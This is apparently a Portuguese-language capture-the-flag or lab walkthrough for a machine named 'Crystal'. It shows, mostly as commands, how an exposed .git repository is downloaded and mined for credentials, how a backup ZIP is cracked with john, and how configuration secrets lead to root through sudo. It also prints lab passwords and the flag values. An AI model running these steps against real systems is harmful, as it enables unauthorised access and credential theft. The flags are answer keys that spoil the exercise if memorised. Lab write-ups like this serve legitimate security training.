# Crystal — 192.168.131.144

## Nmap

```
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http (Apache 2.4.52, Nicepage 4.21.12)
```

## Initial Access — Repositório .git exposto + credenciais em commit history

Nmap com scripts revela repositório `.git` acessível publicamente:

```
80/tcp open http
| http-git:
|   192.168.131.144:80/.git/
|   Git repository found!
|   Last commit message: Security Update
```

Download do repositório:

```bash
wget -r "http://192.168.131.144/.git/"
cd 192.168.131.144/.git
git log
```

Inspecionar commit suspeito ("Security Update" = credenciais removidas):

```bash
git show 44a055daf7a0cd777f28f444c0d29ddf3ff08c54
# diff em configuration/database.php:
# - private $username = "stuart@challenge.lab";
# - private $password = "BreakingBad92";
```

**Credencial encontrada:** `stuart / BreakingBad92`

```bash
ssh stuart@192.168.131.144
```

## local.txt

```
c83b2fa5a27f1b188993c4d1915cb25b
```

## Privilege Escalation — ZIP protegido + Joomla config → sudo ALL

Linpeas encontra `/opt/backup/` com ZIPs acessíveis pelo usuário `stuart`:

```bash
scp stuart@192.168.131.144:/opt/backup/sitebackup3.zip .
zip2john sitebackup3.zip > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
# Senha: codeblue
7z x sitebackup3.zip  # senha: codeblue
grep -r -i 'passw\|secret' joomla/configuration.php
# public $password = 'Password@1';
# public $secret   = 'Ee24zIK4cDhJHL4H'  ← senha do usuário chloe
```

Trocar para `chloe` e escalar:

```bash
su chloe              # senha: Ee24zIK4cDhJHL4H
sudo -l               # User chloe may run: (ALL : ALL) ALL
echo 'Ee24zIK4cDhJHL4H' | sudo -S cat /root/proof.txt
```

## proof.txt

```
881b2e5d1c7b160ac110f20ff672d8ee
```
